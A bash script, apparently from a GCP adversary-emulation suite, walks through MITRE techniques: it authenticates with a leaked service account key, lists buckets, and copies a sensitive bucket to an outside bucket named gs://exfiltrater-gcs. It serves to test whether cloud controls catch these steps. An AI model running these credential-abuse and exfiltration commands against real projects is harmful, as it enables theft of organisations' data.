#!/usr/bin/env bash
source "$(dirname "$0")/common.sh"

# Scenario 3a (default project) — T1619 Cloud Storage Object Discovery,
# T1530 Data from Cloud Storage and T1537 Transfer Data to Cloud Account:
# with the leaked key from scenario 1 the attacker finds the sensitive
# bucket and copies it to a bucket they own in another organization.

PROJECT_ID="${PROJECT_DEFAULT:-mitre-default}"
run_gcloud config set project "$PROJECT_ID"

if [ ! -f key.json ]; then
    echo "[-] key.json not found in $(pwd): run 1a_default.sh first to create the service account key." >&2
    exit 1
fi

export MITRE_TECHNIQUE="T1078.004"
expect_allowed "authenticate with leaked service account key" \
    run_gcloud auth activate-service-account --key-file key.json

# find buckets in project, then check contents in the sensitive bucket
export MITRE_TECHNIQUE="T1619"
expect_allowed "list buckets in the project" run_gsutil ls -p "${PROJECT_ID}"
export MITRE_TECHNIQUE="T1530"
expect_allowed "list sensitive bucket contents" run_gsutil ls gs://"${PROJECT_ID}"-sensitive-ab16/

# exfiltrate data to the attacker-controlled bucket
export MITRE_TECHNIQUE="T1537"
expect_allowed "copy sensitive bucket to external bucket gs://exfiltrater-gcs" \
    run_gsutil -m cp -R gs://"${PROJECT_ID}"-sensitive-ab16/ gs://exfiltrater-gcs

finish_controls
